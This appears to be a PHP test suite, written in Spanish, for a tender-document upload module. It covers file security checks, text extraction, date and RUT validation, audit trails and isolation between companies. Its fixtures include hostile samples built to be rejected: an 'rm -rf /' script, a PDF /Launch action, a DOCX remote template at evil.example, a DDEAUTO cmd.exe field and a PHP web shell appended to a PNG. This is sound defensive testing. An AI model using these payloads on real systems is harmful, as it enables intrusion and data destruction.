<?php
/**
 * Carga y validación documental de la carpeta de oferta (journey del oferente, paso 13).
 * Seguridad del archivo (tipo, ejecutables, macros, JavaScript en PDF, plantillas externas, DDE, bombas ZIP, nombre
 * saneado), extracción de texto (PDF con ToUnicode, DOCX, XLSX), validación de negocio determinista (vigencia respecto
 * del cierre, vigencia mínima y antigüedad que piden las bases, coherencia con lo declarado y el RUT, cobertura del
 * requisito), trazabilidad append-only, y su efecto en el checklist, la viabilidad (eje documental), la auditoría de
 * inadmisibilidad y la API del agente. Aislamiento entre empresas.
 */

require __DIR__ . '/_base.php';
require_once __DIR__ . '/../config/web.php';
require_once __DIR__ . '/../config/documentos_oferta.php';
require_once __DIR__ . '/../config/viabilidad.php';
require_once __DIR__ . '/../config/auditoria_inadmisibilidad.php';
require_once __DIR__ . '/../config/inteligencia.php';

limpiarBase();
$db = getDB();

function api(string $ruta, ?string $key, array $opciones = []): array
{
    $salida = shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg(__DIR__ . '/_endpoint.php') . ' ' . escapeshellarg($ruta) . ' '
        . escapeshellarg(json_encode(['key' => $key] + $opciones)));
    return json_decode((string) $salida, true) ?: ['ok' => false, 'error' => ['mensaje' => (string) $salida]];
}
function pagina(string $script, int $usuario, array $opciones = []): array
{
    $salida = shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg(__DIR__ . '/_panel.php') . ' ' . escapeshellarg($script) . ' '
        . escapeshellarg(json_encode(['usuario' => $usuario] + $opciones)));
    return json_decode((string) $salida, true) ?: ['status' => 0, 'cuerpo' => (string) $salida, 'flashes' => []];
}

/* ------------------------------------------------------------------ generadores de archivos de prueba */

$dir = sys_get_temp_dir() . '/licitapp_docs_' . getmypid();
@mkdir($dir, 0700, true);

/** PDF real de una página con el texto en Helvetica (flujo FlateDecode); $extra se agrega al catálogo. */
function pdfConTexto(string $ruta, array $lineas, string $extraCatalogo = ''): string
{
    $ops = "BT /F1 11 Tf 50 780 Td 14 TL\n";
    foreach ($lineas as $l) {
        $ops .= '(' . strtr(mb_convert_encoding($l, 'Windows-1252', 'UTF-8'), ['\\' => '\\\\', '(' => '\\(', ')' => '\\)']) . ") Tj T*\n";
    }
    $ops .= "ET\n";
    $z = gzcompress($ops);
    $objs = [
        "<< /Type /Catalog /Pages 2 0 R $extraCatalogo>>",
        '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
        '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>',
        '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
        '<< /Length ' . strlen($z) . " /Filter /FlateDecode >>\nstream\n$z\nendstream",
    ];
    $pdf = "%PDF-1.4\n";
    $offs = [];
    foreach ($objs as $k => $o) {
        $offs[] = strlen($pdf);
        $pdf .= ($k + 1) . " 0 obj\n$o\nendobj\n";
    }
    $xref = strlen($pdf);
    $pdf .= "xref\n0 " . (count($objs) + 1) . "\n0000000000 65535 f \n";
    foreach ($offs as $o) {
        $pdf .= sprintf("%010d 00000 n \n", $o);
    }
    $pdf .= "trailer << /Size " . (count($objs) + 1) . " /Root 1 0 R >>\nstartxref\n$xref\n%%EOF\n";
    file_put_contents($ruta, $pdf);
    return $ruta;
}

/** DOCX mínimo válido con párrafos; $extra: [nombre => contenido] de partes adicionales; $rels: relaciones extra de document.xml. */
function docxConTexto(string $ruta, array $parrafos, array $extra = [], string $rels = ''): string
{
    $zip = new ZipArchive();
    $zip->open($ruta, ZipArchive::CREATE | ZipArchive::OVERWRITE);
    $zip->addFromString('[Content_Types].xml', '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        . '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
        . '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>');
    $zip->addFromString('_rels/.rels', '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>');
    $zip->addFromString('word/_rels/document.xml.rels', '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' . $rels . '</Relationships>');
    $cuerpo = implode('', array_map(static fn (string $p): string => '<w:p><w:r><w:t xml:space="preserve">' . htmlspecialchars($p, ENT_XML1) . '</w:t></w:r></w:p>', $parrafos));
    $zip->addFromString('word/document.xml', '<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>' . $cuerpo . '</w:body></w:document>');
    foreach ($extra as $n => $c) {
        $zip->addFromString($n, $c);
    }
    $zip->close();
    return $ruta;
}

/** XLSX mínimo con una hoja (filas de celdas de texto/número). */
function xlsxConFilas(string $ruta, array $filas): string
{
    $zip = new ZipArchive();
    $zip->open($ruta, ZipArchive::CREATE | ZipArchive::OVERWRITE);
    $zip->addFromString('[Content_Types].xml', '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        . '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>'
        . '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
        . '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>');
    $zip->addFromString('_rels/.rels', '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>');
    $zip->addFromString('xl/workbook.xml', '<?xml version="1.0" encoding="UTF-8"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Precios" sheetId="1" r:id="rId1"/></sheets></workbook>');
    $zip->addFromString('xl/_rels/workbook.xml.rels', '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>');
    $xml = '';
    foreach ($filas as $i => $fila) {
        $xml .= '<row r="' . ($i + 1) . '">';
        foreach ($fila as $v) {
            $xml .= is_numeric($v) ? "<c><v>$v</v></c>" : '<c t="inlineStr"><is><t>' . htmlspecialchars((string) $v, ENT_XML1) . '</t></is></c>';
        }
        $xml .= '</row>';
    }
    $zip->addFromString('xl/worksheets/sheet1.xml', '<?xml version="1.0" encoding="UTF-8"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData>' . $xml . '</sheetData></worksheet>');
    $zip->close();
    return $ruta;
}

$rechaza = static function (callable $f, string $desc, ?string $contiene = null): void {
    try {
        $f();
        check(false, $desc);
    } catch (InvalidArgumentException $e) {
        check($contiene === null || str_contains($e->getMessage(), $contiene), $desc . ($contiene !== null && !str_contains($e->getMessage(), $contiene) ? ' (mensaje: ' . $e->getMessage() . ')' : ''));
    }
};

/* ------------------------------------------------------------------ 1. seguridad del archivo */

seccion('Seguridad: nombre saneado, sin traversal');
check(sanearNombreArchivo('../../etc/passwd') === 'passwd', 'quita directorios y ".." del nombre');
check(sanearNombreArchivo("C:\\Users\\x\\boleta\x00.pdf") === 'boleta .pdf' || sanearNombreArchivo("C:\\Users\\x\\boleta\x00.pdf") === 'boleta.pdf', 'quita rutas de Windows y bytes nulos');
check(!preg_match('/[\x{202E}]/u', sanearNombreArchivo("factura\u{202E}fdp.exe")), 'quita caracteres bidi que disfrazan la extensión');
check(sanearNombreArchivo('...') === 'documento', 'un nombre vacío tras sanear queda como "documento"');
check(mb_strlen(sanearNombreArchivo(str_repeat('a', 400) . '.pdf')) <= 200 && str_ends_with(sanearNombreArchivo(str_repeat('a', 400) . '.pdf'), '.pdf'), 'recorta nombres largos conservando la extensión');

seccion('Seguridad: rechaza ejecutables y contenido activo');
file_put_contents("$dir/exe.pdf", "MZ\x90\x00" . str_repeat("\x00", 200));
$rechaza(static fn () => inspeccionarArchivo("$dir/exe.pdf", 'pdf'), 'rechaza un ejecutable de Windows con extensión .pdf', 'ejecutable');
file_put_contents("$dir/script.pdf", "#!/bin/sh\nrm -rf /\n");
$rechaza(static fn () => inspeccionarArchivo("$dir/script.pdf", 'pdf'), 'rechaza un script con extensión .pdf', 'script');
pdfConTexto("$dir/js.pdf", ['Hola'], '/OpenAction << /S /JavaScript /JS (app.alert(1)) >> ');
$rechaza(static fn () => inspeccionarArchivo("$dir/js.pdf", 'pdf'), 'rechaza un PDF con JavaScript', 'JavaScript');
pdfConTexto("$dir/js-hex.pdf", ['Hola'], '/OpenAction << /S /J#61vaScript /J#53 (x) >> ');
$rechaza(static fn () => inspeccionarArchivo("$dir/js-hex.pdf", 'pdf'), 'rechaza JavaScript escondido con escapes #xx en el nombre', 'JavaScript');
pdfConTexto("$dir/launch.pdf", ['Hola'], '/OpenAction << /S /Launch /F (calc.exe) >> ');
$rechaza(static fn () => inspeccionarArchivo("$dir/launch.pdf", 'pdf'), 'rechaza un PDF con acción /Launch', 'Launch');
pdfConTexto("$dir/emb.pdf", ['Hola'], '/Names << /EmbeddedFiles << /Names [(a.exe) 9 0 R] >> >> ');
$rechaza(static fn () => inspeccionarArchivo("$dir/emb.pdf", 'pdf'), 'rechaza un PDF con archivos incrustados', 'incrustados');
docxConTexto("$dir/macro.docx", ['Hola'], ['word/vbaProject.bin' => 'xx']);
$rechaza(static fn () => inspeccionarArchivo("$dir/macro.docx", 'docx'), 'rechaza un DOCX con macros (vbaProject.bin)', 'macros');
docxConTexto("$dir/plantilla.docx", ['Hola'], [], '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/>');
$rechaza(static fn () => inspeccionarArchivo("$dir/plantilla.docx", 'docx'), 'rechaza un DOCX que carga una plantilla remota', 'externos');
docxConTexto("$dir/dde.docx", ['{ DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc" }']);
$rechaza(static fn () => inspeccionarArchivo("$dir/dde.docx", 'docx'), 'rechaza un DOCX con campos DDE', 'DDE');
docxConTexto("$dir/bomba.docx", ['Hola'], ['word/media/relleno.bin' => str_repeat("\0", 12 * 1024 * 1024)]);
$rechaza(static fn () => inspeccionarArchivo("$dir/bomba.docx", 'docx'), 'rechaza una bomba de descompresión', 'bomba');
xlsxConFilas("$dir/no-es-docx.docx", [['a']]);
$rechaza(static fn () => inspeccionarArchivo("$dir/no-es-docx.docx", 'docx'), 'rechaza un XLSX renombrado a .docx', 'no corresponde');
$img = imagecreatetruecolor(10, 10);
imagepng($img, "$dir/poliglota.png");
file_put_contents("$dir/poliglota.png", '<?php system($_GET["c"]); ?>', FILE_APPEND);
$rechaza(static fn () => inspeccionarArchivo("$dir/poliglota.png", 'png'), 'rechaza una imagen con código PHP incrustado', 'código');
check(inspeccionarArchivo(pdfConTexto("$dir/ok.pdf", ['Hola mundo']), 'pdf')['avisos'] === [], 'un PDF limpio pasa la inspección');
check(inspeccionarArchivo(docxConTexto("$dir/ok.docx", ['Hola']), 'docx')['avisos'] === [], 'un DOCX limpio pasa la inspección');

seccion('Extracción de texto (PDF, DOCX, XLSX; imagen sin OCR)');
$t = extraerTextoDocumento(pdfConTexto("$dir/texto.pdf", ['Boleta de garantía de seriedad de la oferta', 'Vigente hasta el 15/03/2027']), 'pdf');
check($t['estado'] === 'ok' && str_contains($t['texto'], 'Boleta de garantía') && str_contains($t['texto'], '15/03/2027') && $t['paginas'] === 1,
    'extrae el texto de un PDF comprimido (con tildes) y cuenta sus páginas');
$t = extraerTextoDocumento(docxConTexto("$dir/texto.docx", ['Declaración jurada simple', 'Declaro bajo juramento no tener conflicto de intereses.']), 'docx');
check($t['estado'] === 'ok' && str_contains($t['texto'], 'Declaro bajo juramento'), 'extrae el texto de un DOCX');
$t = extraerTextoDocumento(xlsxConFilas("$dir/texto.xlsx", [['Partida', 'Cantidad', 'Precio'], ['Hormigón H30', 120, 95000]]), 'xlsx');
check($t['estado'] === 'ok' && str_contains($t['texto'], 'Hormigón H30 | 120 | 95000') && str_contains($t['texto'], 'Hoja: Precios'), 'extrae las filas de un XLSX con su hoja');
$t = extraerTextoDocumento("$dir/poliglota.png", 'png');
check($t['estado'] === 'no_soportado' && str_contains($t['detalle'], 'OCR'), 'una imagen se marca sin texto (OCR no instalado), sin inventar contenido');

/* ------------------------------------------------------------------ 2. validación de negocio (pura, fechas fijas) */

seccion('Validación de negocio determinista (fechas fijas)');
$ctx = ['fecha_cierre' => '2027-01-10 15:00:00', 'rut_empresa' => '76555555-8', 'hoy' => '2026-12-20'];
$ext = static fn (string $texto): array => ['estado' => 'ok', 'texto' => $texto, 'caracteres' => mb_strlen($texto)];
$reqGar = ['id' => 1, 'titulo' => 'Boleta de garantía de seriedad de la oferta', 'detalle' => null, 'tipo' => 'garantia', 'excluyente' => true];
$docBase = ['id' => 1, 'nombre' => 'garantia.pdf', 'mime' => 'application/pdf', 'sha256' => str_repeat('a', 64), 'vence_declarado' => null, 'emitido_declarado' => null];
$textoGar = "BOLETA DE GARANTÍA BANCARIA N° 1234\nTomador: Constructora Uno SpA RUT 76.555.555-8\nGarantiza la seriedad de la oferta\nVigente hasta el 15/04/2027";
$v = validarDocumentoOferta($docBase, $reqGar, $ext($textoGar), $ctx);
check($v['estado'] === 'valido' && $v['vigencia'] === 'vigente' && $v['vence'] === '2027-04-15' && $v['vence_fuente'] === 'extraida' && $v['cobertura'] === 'cubre',
    'garantía vigente tras el cierre que cubre el requisito → válida (fecha extraída del texto)');
$cita = array_values(array_filter($v['motivos'], static fn (array $m): bool => $m['clave'] === 'vigente'))[0]['cita'] ?? '';
check(str_contains($cita, 'vigente hasta') && str_contains($cita, '15/04/2027'), 'el motivo de vigencia cita el fragmento del documento');
check(in_array('rut_ok', array_column($v['motivos'], 'clave'), true) && $v['coherencia'] === 'ok', 'coherencia: el documento menciona el RUT de la empresa');
check($v['regla_version'] === DOCUMENTOS_REGLA_VERSION && strlen($v['huella']) === 64 && $v['inputs']['referencia'] === '2027-01-10', 'trae versión de regla, huella e insumos (referencia = cierre)');
check(validarDocumentoOferta($docBase, $reqGar, $ext($textoGar), $ctx)['huella'] === $v['huella'], 'determinista: mismos insumos, misma huella');

$v = validarDocumentoOferta($docBase, $reqGar, $ext(str_replace('15/04/2027', '05/01/2027', $textoGar)), $ctx);
check($v['estado'] === 'vencido' && $v['vigencia'] === 'vencido' && $v['motivos'][array_search('vencido', array_column($v['motivos'], 'clave'))]['severidad'] === 'bloquea',
    'vence antes del cierre → vencido (bloquea)');
$v = validarDocumentoOferta($docBase, $reqGar, $ext(str_replace('15/04/2027', '25/01/2027', $textoGar)), $ctx);
check($v['estado'] === 'por_vencer' && $v['vigencia'] === 'por_vencer', 'vence pocos días después del cierre → por vencer (cubre, con aviso)');
$v = validarDocumentoOferta($docBase + [], ['detalle' => 'La garantía deberá tener una vigencia mínima de 120 días desde el cierre.'] + $reqGar, $ext($textoGar), $ctx);
check($v['estado'] === 'vencido' && in_array('vigencia_insuficiente', array_column($v['motivos'], 'clave'), true),
    'las bases piden vigencia mínima de 120 días y vence antes → vencido por vigencia insuficiente');

$v = validarDocumentoOferta(['vence_declarado' => '2027-06-30'] + $docBase, $reqGar, $ext($textoGar), $ctx);
check($v['coherencia'] === 'alerta' && $v['estado'] === 'revisar' && $v['vence'] === '2027-04-15' && in_array('vence_incoherente', array_column($v['motivos'], 'clave'), true),
    'lo declarado (30-06) no coincide con el documento (15-04) → alerta de coherencia, usa la fecha más temprana y queda por revisar');
$v = validarDocumentoOferta($docBase, $reqGar, $ext(str_replace('76.555.555-8', '96.777.777-3', $textoGar)), $ctx);
check($v['coherencia'] === 'alerta' && $v['estado'] === 'revisar' && in_array('rut_distinto', array_column($v['motivos'], 'clave'), true),
    'el documento es de otro RUT → alerta de coherencia (revisar)');

$reqCert = ['id' => 2, 'titulo' => 'Certificado de vigencia de la sociedad', 'detalle' => 'Con una antigüedad no superior a 30 días.', 'tipo' => 'administrativo', 'excluyente' => true];
$textoCert = "CERTIFICADO DE VIGENCIA\nRegistro de Empresas y Sociedades\nLa sociedad Constructora Uno SpA se encuentra vigente.\nFecha de emisión: 01/10/2026";
$v = validarDocumentoOferta($docBase, $reqCert, $ext($textoCert), $ctx);
check($v['estado'] === 'vencido' && $v['vigencia'] === 'antiguo' && $v['emitido'] === '2026-10-01', 'emitido con más antigüedad que la permitida por las bases → vencido (antiguo)');
$v = validarDocumentoOferta($docBase, $reqCert, $ext(str_replace('01/10/2026', '28 de diciembre de 2026', $textoCert)), $ctx);
check($v['estado'] === 'valido' && $v['emitido'] === '2026-12-28', 'emisión reciente (fecha en palabras) → válido');

$reqDj = ['id' => 3, 'titulo' => 'Declaración jurada de ausencia de conflicto de intereses', 'detalle' => null, 'tipo' => 'administrativo', 'excluyente' => true];
$v = validarDocumentoOferta(['nombre' => 'precios.xlsx'] + $docBase, $reqDj, $ext("Partida | Cantidad | Precio\nHormigón H30 | 120 | 95000"), $ctx);
check($v['estado'] === 'no_cubre' && $v['cobertura'] === 'no_cubre', 'una planilla de precios no cubre una declaración jurada → no cubre');
$v = validarDocumentoOferta($docBase, $reqDj, $ext("DECLARACIÓN JURADA SIMPLE\nDeclaro bajo juramento no tener conflicto de intereses con el organismo."), $ctx);
check($v['estado'] === 'valido' && $v['cobertura'] === 'cubre', 'una declaración jurada con el contenido pedido → cubre y es válida (sin fecha: no exige vigencia)');
$v = validarDocumentoOferta(['nombre' => 'foto.jpg'] + $docBase, $reqDj, ['estado' => 'no_soportado', 'texto' => null, 'detalle' => 'Imagen: requiere OCR.'], $ctx);
check($v['estado'] === 'revisar' && $v['cobertura'] === 'no_verificable' && $v['coherencia'] === 'no_verificable', 'sin texto legible (imagen) → por revisar, no se inventa la cobertura');
$v = validarDocumentoOferta($docBase, $reqGar, $ext("BOLETA DE GARANTÍA de seriedad de la oferta, tomador RUT 76.555.555-8"), $ctx);
check($v['estado'] === 'revisar' && in_array('sin_vencimiento', array_column($v['motivos'], 'clave'), true), 'una garantía sin fecha de vencimiento → por revisar (pide declararla)');

/* ------------------------------------------------------------------ 3. flujo completo en la carpeta */

seccion('Flujo: subir, registrar el original y validar contra el requisito');
$cebra = crearCuentaConPerfil('Constructora Uno', perfilCebra());
$ana = crearUsuario($cebra['id'], 'ana@uno.test', 'Ana Pérez', 'admin');
guardarRutEmpresa($cebra['id'], '76.555.555-8');
$otra = crearCuentaConPerfil('Otra', perfilCebra());
$zoe = crearUsuario($otra['id'], 'zoe@otra.test', 'Zoe', 'admin');
$autor = ['usuario_id' => $ana['id'], 'api_key_id' => null, 'origen' => 'panel'];
$cierre = date('Y-m-d 15:00:00', strtotime('+10 days'));
$db->prepare("INSERT INTO licitaciones (codigo_externo, nombre, codigo_estado, estado, organismo_codigo, organismo_nombre, region, moneda, monto_estimado,
        fecha_publicacion, fecha_cierre, huella, fuente_ultima, ingested_at)
    VALUES ('9991-12-LE26', 'Construcción de empalmes', 5, 'Publicada', '5001', 'I MUNICIPALIDAD DE PENCO', 'Región del Biobío', 'CLP', 23000000, NOW() - INTERVAL 3 DAY, ?, 'h1', 'api', NOW())")
    ->execute([$cierre]);
$l = licitacionDeOferta($cebra['id'], '9991-12-LE26');
$lid = $l['id'];
check(validacionDocumentalDisponible(true), 'la migración 044 está aplicada en la base de tests');
$gar = guardarItemOferta($cebra['id'], $lid, ['clase' => 'requisito', 'titulo' => 'Boleta de garantía de seriedad de la oferta', 'tipo' => 'garantia', 'excluyente' => true,
    'fuente_archivo' => 'Bases administrativas.pdf', 'fuente_pagina' => '8'], $autor);
$f30 = guardarItemOferta($cebra['id'], $lid, ['clase' => 'requisito', 'titulo' => 'Certificado de antecedentes laborales y previsionales (F30)', 'tipo' => 'administrativo', 'excluyente' => true], $autor);
$dj = guardarItemOferta($cebra['id'], $lid, ['clase' => 'requisito', 'titulo' => 'Declaración jurada de ausencia de conflicto de intereses', 'tipo' => 'administrativo', 'excluyente' => true], $autor);

$a0 = auditarInadmisibilidad($cebra['id'], '9991-12-LE26');
check($a0['estado'] === 'no_admisible' && count(array_filter($a0['causales'], static fn (array $c): bool => $c['clave'] === 'requisito_excluyente_pendiente')) === 3,
    'antes de subir: 3 excluyentes pendientes bloquean la auditoría');

$venceOk = date('d/m/Y', strtotime('+90 days'));
$r = subirDocumentoOferta($cebra['id'], $l, pdfConTexto("$dir/boleta.pdf", ['BOLETA DE GARANTÍA BANCARIA N° 99', 'Tomador: Constructora Uno SpA, RUT 76.555.555-8',
    'Garantiza la seriedad de la oferta', "Vigente hasta el $venceOk"]), '../../Boleta Garantía.pdf', ['item_id' => (string) $gar['id']], $autor, false);
$doc = $r['documento'];
check($doc['nombre'] === 'Boleta Garantía.pdf' && $doc['nombre_original'] === 'Boleta Garantía.pdf' && $doc['mime'] === 'application/pdf'
    && $doc['sha256'] === hash_file('sha256', "$dir/boleta.pdf") && (int) $doc['bytes'] === filesize("$dir/boleta.pdf")
    && (int) $doc['subido_por'] === $ana['id'] && $doc['licitacion_id'] === $lid && $doc['account_id'] === $cebra['id'] && !empty($doc['created_at']),
    'registra el original: nombre saneado, MIME, tamaño, SHA-256, fecha, cuenta, licitación y quién lo subió');
$ruta = rutaDocumento($doc);
check(is_file($ruta) && !str_contains(realpath($ruta), '/public/') && basename($ruta) === $doc['sha256'], 'el archivo queda fuera del webroot, nombrado por su SHA-256 (no adivinable por nombre)');
check($r['validacion']['estado'] === 'valido' && $r['validacion']['guardada'] && $r['requisito_marcado'] && $r['requisito']['estado'] === 'listo'
    && $r['requisito']['documento_id'] === $doc['id'], 'la boleta vigente valida, se asocia al requisito y lo deja listo');
check((int) valor('SELECT COUNT(*) FROM documento_textos WHERE documento_id = ? AND estado = ?', [$doc['id'], 'ok']) === 1, 'guarda el texto extraído del PDF');
$bitacora = array_column(bitacoraOferta($cebra['id'], $lid, 20), 'campo');
check(in_array('estado', $bitacora, true) && in_array('documento_id', $bitacora, true), 'asociar el documento y marcar listo quedan en la bitácora (se pueden deshacer)');

$venceMal = date('d/m/Y', strtotime('+3 days'));
$r2 = subirDocumentoOferta($cebra['id'], $l, pdfConTexto("$dir/f30.pdf", ['CERTIFICADO DE ANTECEDENTES LABORALES Y PREVISIONALES (F30)', 'Dirección del Trabajo',
    'Empresa RUT 76.555.555-8', "Fecha de vencimiento: $venceMal"]), 'F30.pdf', ['item_id' => (string) $f30['id']], $autor, false);
check($r2['validacion']['estado'] === 'vencido' && !$r2['requisito_marcado'] && $r2['requisito']['estado'] === 'pendiente', 'el F30 que vence antes del cierre queda vencido y el requisito sigue pendiente');

$r3 = subirDocumentoOferta($cebra['id'], $l, xlsxConFilas("$dir/precios.xlsx", [['Partida', 'Cantidad', 'Precio'], ['Empalme', 10, 450000]]), 'Precios.xlsx',
    ['item_id' => (string) $dj['id']], $autor, false);
check($r3['validacion']['estado'] === 'no_cubre' && $r3['requisito']['estado'] === 'pendiente', 'una planilla asociada a la declaración jurada → no cubre, el requisito sigue pendiente');

$rechaza(static fn () => subirDocumentoOferta($cebra['id'], $l, "$dir/js.pdf", 'bases.pdf', [], $autor, false), 'la subida a la carpeta rechaza un PDF con JavaScript', 'JavaScript');
$rechaza(static fn () => subirDocumentoOferta($cebra['id'], $l, "$dir/ok.pdf", 'x.pdf', ['item_id' => '999999'], $autor, false), 'no deja asociar un requisito que no es de la carpeta');
$rechaza(static fn () => subirDocumentoOferta($cebra['id'], $l, "$dir/ok.pdf", 'x.pdf', ['emitido' => date('Y-m-d', strtotime('+5 days'))], $autor, false), 'rechaza una emisión declarada futura');

seccion('Estado documental, viabilidad y auditoría');
$e = estadoDocumentalCarpeta($cebra['id'], $lid);
$sit = array_column($e['requisitos'], 'situacion', 'item_id');
check($sit[$gar['id']] === 'cubierto' && $sit[$f30['id']] === 'vencido' && $sit[$dj['id']] === 'no_cubre', 'por requisito: cubierto / vencido / no cubre');
check($e['resumen']['cubiertos'] === 1 && $e['resumen']['vencidos'] === 1 && $e['resumen']['excluyentes_sin_cubrir'] === 2, 'el resumen cuenta cubiertos, vencidos y excluyentes sin cubrir');
$a1 = auditarInadmisibilidad($cebra['id'], '9991-12-LE26');
$claves = array_column($a1['causales'], 'clave', 'item_id');
check(!isset($claves[$gar['id']]), 'auditoría: el requisito con documento válido deja de ser causal');
check(($claves[$f30['id']] ?? null) === 'documento_vencido' && $a1['estado'] === 'no_admisible', 'auditoría: el documento vencido de un excluyente bloquea');
$cDj = array_values(array_filter($a1['causales'], static fn (array $c): bool => $c['item_id'] === $dj['id']))[0] ?? null;
check($cDj && $cDj['clave'] === 'requisito_excluyente_pendiente' && str_contains($cDj['detalle'], 'no lo cubre') && str_contains($cDj['fuente'], 'Precios.xlsx'),
    'auditoría: el excluyente cuyo documento no lo cubre sigue bloqueando y cita el documento');
check($a1['regla_version'] === AUDITORIA_REGLA_VERSION && isset($a1['inputs']['documental']['vencidos']), 'auditoría v2 guarda el resumen documental en sus insumos');
$vi = diagnosticarViabilidad($cebra['id'], '9991-12-LE26');
check($vi['ejes']['documental']['estado'] === 'rojo' && str_contains($vi['ejes']['documental']['motivo'], 'vencido'), 'viabilidad: un documento excluyente vencido deja el eje documental en rojo');
check(in_array('documentos_vencidos', array_column($vi['ejes']['documental']['senales'], 'clave'), true) && $vi['regla_version'] === VIABILIDAD_REGLA_VERSION, 'viabilidad (v2+) cita las señales documentales');

// Se corrige: F30 vigente y la declaración jurada correcta.
$venceBien = date('Y-m-d', strtotime('+120 days'));
subirDocumentoOferta($cebra['id'], $l, pdfConTexto("$dir/f30b.pdf", ['CERTIFICADO DE ANTECEDENTES LABORALES Y PREVISIONALES (F30)', 'Dirección del Trabajo', 'Empresa RUT 76.555.555-8']),
    'F30 nuevo.pdf', ['item_id' => (string) $f30['id'], 'vence' => $venceBien], $autor, false);
subirDocumentoOferta($cebra['id'], $l, docxConTexto("$dir/dj.docx", ['DECLARACIÓN JURADA SIMPLE', 'Declaro bajo juramento no tener conflicto de intereses con la I. Municipalidad de Penco.',
    'Constructora Uno SpA, RUT 76.555.555-8']), 'DJ conflicto.docx', ['item_id' => (string) $dj['id']], $autor, false);
$a2 = auditarInadmisibilidad($cebra['id'], '9991-12-LE26');
check($a2['bloqueos'] === 0 && !array_intersect(['documento_vencido', 'requisito_excluyente_pendiente'], array_column($a2['causales'], 'clave')),
    'con los documentos corregidos (vencimiento declarado y DJ válida) ya no hay causales documentales que bloqueen');
check(diagnosticarViabilidad($cebra['id'], '9991-12-LE26')['ejes']['documental']['estado'] === 'verde', 'y el eje documental de la viabilidad vuelve a verde');

seccion('Trazabilidad append-only');
$n0 = (int) valor('SELECT COUNT(*) FROM documento_validaciones WHERE account_id = ? AND documento_id = ?', [$cebra['id'], $doc['id']]);
validarYGuardarDocumento($cebra['id'], $doc['id'], $gar['id'], $autor);
estadoDocumentalCarpeta($cebra['id'], $lid, true, $autor);
check((int) valor('SELECT COUNT(*) FROM documento_validaciones WHERE account_id = ? AND documento_id = ?', [$cebra['id'], $doc['id']]) === $n0,
    'revalidar sin cambios no agrega filas (huella igual)');
$db->prepare('UPDATE cuenta_documentos SET vence_declarado = ? WHERE id = ?')->execute([date('Y-m-d', strtotime('+2 days')), $doc['id']]);
$vNueva = validarYGuardarDocumento($cebra['id'], $doc['id'], $gar['id'], $autor);
$hist = historialValidacionesDocumento($cebra['id'], $doc['id']);
check($vNueva['guardada'] && $vNueva['estado'] === 'vencido' && count($hist) === $n0 + 1 && $hist[0]['estado'] === 'valido' && end($hist)['estado'] === 'vencido',
    'un cambio agrega una fila nueva y conserva el historial (válido → vencido)');
check(end($hist)['regla_version'] === DOCUMENTOS_REGLA_VERSION && (int) end($hist)['validado_por'] === $ana['id'], 'cada resultado guarda versión de regla y quién lo validó');

seccion('Aislamiento entre empresas');
$rechaza(static fn () => validarYGuardarDocumento($otra['id'], $doc['id'], null, $autor), 'otra empresa no puede validar el documento');
$eOtra = estadoDocumentalCarpeta($otra['id'], $lid);
check($eOtra['documentos_sueltos'] === [] && $eOtra['requisitos'] === [], 'otra empresa ve su propia carpeta (vacía) para el mismo código');
check(textoDocumento($otra['id'], $doc['id']) === null, 'otra empresa no lee el texto extraído');
check(pagina('documento.php', $zoe['id'], ['get' => ['id' => $doc['id']]])['status'] === 404, 'otra empresa no descarga el archivo');
// (el arnés del panel devuelve JSON: se descarga un PDF ASCII para no mezclar binario en la respuesta)
file_put_contents("$dir/ascii.pdf", "%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n");
$docAscii = subirDocumentoOferta($cebra['id'], $l, "$dir/ascii.pdf", 'Bases.pdf', ['tipo' => 'bases'], $autor, false)['documento'];
$desc = pagina('documento.php', $ana['id'], ['get' => ['id' => $docAscii['id']]]);
